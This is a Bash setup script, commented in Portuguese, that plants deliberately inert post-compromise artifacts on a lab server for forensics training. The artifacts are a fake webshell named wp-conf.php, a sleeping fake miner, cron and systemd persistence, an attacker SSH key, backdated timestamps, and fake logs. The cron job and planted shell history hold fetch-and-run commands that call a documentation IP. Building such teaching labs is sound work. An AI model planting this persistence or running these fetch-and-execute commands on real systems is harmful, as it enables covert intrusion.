#!/bin/bash
# =============================================================================
# userdata-victim.sh  —  planta o "estado pós-comprometimento" do laboratório
# -----------------------------------------------------------------------------
# IMPORTANTE: TODOS os artefatos abaixo são INERTES e marcados como LAB.
#   - A "webshell" NÃO executa comandos: o base64 decodifica para um marcador.
#   - O "minerador" só dorme/consome CPU de leve; não minera nada.
#   - A persistência faz beacon para um IP de DOCUMENTAÇÃO (RFC 5737, TEST-NET),
#     que não roteia para lugar nenhum — gera IOC em VPC Flow Logs, sem risco.
# O objetivo é dar artefatos REALISTAS PARA ANALISAR, não malware funcional.
# =============================================================================
set -x
exec > /var/log/lab-setup.log 2>&1

export DEBIAN_FRONTEND=noninteractive
apt-get update -y
apt-get install -y apache2 php libapache2-mod-php curl unzip jq

# AWS CLI v2: a AMI do Ubuntu não traz o CLI, e sem ele a vítima não consegue
# enviar o dump de memória ao bucket de evidências (Fase 3.1 e 01-coleta-memoria).
curl -sL -o /tmp/awscliv2.zip https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip \
  && unzip -q /tmp/awscliv2.zip -d /tmp && /tmp/aws/install \
  && rm -rf /tmp/aws /tmp/awscliv2.zip || echo "AWS CLI: instale manualmente durante o lab"

# App web "vulnerável" (apenas estática — o comprometimento é PRÉ-PLANTADO,
# não há RCE real exposto). Restrição de rede é feita pelo Security Group.
mkdir -p /var/www/html/uploads
cat > /var/www/html/index.html <<'HTML'
<h1>Loja Exemplo LTDA</h1><p>Sistema de pedidos v2.3</p>
HTML

# Pré-stage do AVML (captura de memória) para a aula fluir mesmo após quarentena.
# Normalmente o perito traz seu próprio binário estático; aqui deixamos pronto.
# Versão fixada: a release v0.22.0 saiu sem binários, e o link "latest" devolvia
# uma página "Not Found" de 9 bytes gravada no lugar do programa.
curl -fsSL -o /usr/local/bin/avml \
  https://github.com/microsoft/avml/releases/download/v0.21.0/avml \
  && chmod +x /usr/local/bin/avml || echo "AVML: baixe manualmente durante o lab"

# --- TEMPO DO INCIDENTE (para a linha do tempo) ------------------------------
INCIDENT_TS="2025-11-18 03:14:07"

# --- ARTEFATO 1: webshell INERTE em diretório de uploads ---------------------
# Nome que tenta se passar por arquivo de WordPress. O conteúdo tem o "cheiro"
# de webshell (blob base64), mas NUNCA chama eval/system. O base64 decodifica
# para um marcador benigno. O aluno deve: achar o arquivo suspeito -> decodar
# o base64 -> reconhecer o padrão.
PAYLOAD_B64=$(printf '%s' 'echo "LAB ARTIFACT - INC-001 - webshell inerte";' | base64)
cat > /var/www/html/uploads/wp-conf.php <<PHP
<?php
/* LAB-ARTIFACT: arquivo plantado para o laboratorio de forense (inerte). */
\$payload = base64_decode("${PAYLOAD_B64}");
/* Em uma webshell REAL, o conteudo decodificado seria passado a eval()/system()
   com entrada do atacante (ex.: \$_GET['cmd']). Aqui isso e' OMITIDO de proposito:
   o \$payload nunca e' executado. */
PHP
touch -d "$INCIDENT_TS" /var/www/html/uploads/wp-conf.php

# --- ARTEFATO 2: "minerador" INERTE ------------------------------------------
# Binário com nome típico de minerador, mas só dorme. Config com IOCs (string).
cat > /usr/local/bin/.kdevtmpfsi <<'SH'
#!/bin/bash
# LAB-ARTIFACT: falso minerador (nao minera nada; apenas mantem o processo vivo)
while true; do :; sleep 30; done
SH
chmod +x /usr/local/bin/.kdevtmpfsi

cat > /etc/.miner.conf <<'CONF'
# LAB-ARTIFACT (IOCs de string, sem funcao real)
pool: pool.mineroexemplo.invalid:3333
wallet: 49Lab0F0rensicWalletExampleDoNotUse000000000000
CONF
touch -d "$INCIDENT_TS" /usr/local/bin/.kdevtmpfsi /etc/.miner.conf

# --- ARTEFATO 3: persistência (cron + systemd) -------------------------------
# Cron faz "beacon" para IP de documentacao (RFC5737) -> IOC em VPC Flow Logs.
cat > /etc/cron.d/apache-update <<'CRON'
# LAB-ARTIFACT: persistencia plantada (beacon inofensivo p/ TEST-NET 203.0.113.0/24)
*/5 * * * * root /usr/bin/curl -m 3 -s http://203.0.113.10/c2 >/dev/null 2>&1
@reboot root /usr/local/bin/.kdevtmpfsi &
CRON

cat > /etc/systemd/system/sys-health.service <<'UNIT'
[Unit]
Description=System Health Monitor
[Service]
ExecStart=/usr/local/bin/.kdevtmpfsi
Restart=always
[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload
systemctl enable --now sys-health.service

# Chave SSH "do atacante" em authorized_keys (chave de exemplo, marcada).
mkdir -p /home/ubuntu/.ssh
cat >> /home/ubuntu/.ssh/authorized_keys <<'KEY'
ssh-rsa AAAAB3NzaC1yc2ELABARTIFACTexamplekeyDoNotUse== attacker@lab-artifact
KEY
touch -d "$INCIDENT_TS" /etc/cron.d/apache-update /home/ubuntu/.ssh/authorized_keys

# --- ARTEFATO 4: histórico de comandos suspeito ------------------------------
# Apenas TEXTO gravado no history (nao e' executado). Conta a "historia" do ataque.
cat >> /root/.bash_history <<'HIST'
id
uname -a
wget http://203.0.113.10/x.sh -O /tmp/x.sh
chmod +x /tmp/x.sh
/tmp/x.sh
curl -s http://203.0.113.10/miner -o /usr/local/bin/.kdevtmpfsi
crontab -l
aws iam create-user --user-name svc-backup-prod
HIST
touch -d "$INCIDENT_TS" /root/.bash_history

# --- ARTEFATO 5: logs de acesso web "do exploit" -----------------------------
cat >> /var/log/apache2/access.log <<'LOG'
203.0.113.10 - - [18/Nov/2025:03:12:55 +0000] "GET /uploads/wp-conf.php?probe=1 HTTP/1.1" 200 12 "-" "curl/7.81"
203.0.113.10 - - [18/Nov/2025:03:13:40 +0000] "POST /uploads/wp-conf.php HTTP/1.1" 200 34 "-" "Mozilla/5.0"
203.0.113.10 - - [18/Nov/2025:03:14:07 +0000] "GET /uploads/wp-conf.php?dl=db.sql HTTP/1.1" 200 90211 "-" "curl/7.81"
LOG

echo "LAB SETUP CONCLUIDO em $(date)" >> /var/log/lab-setup.log
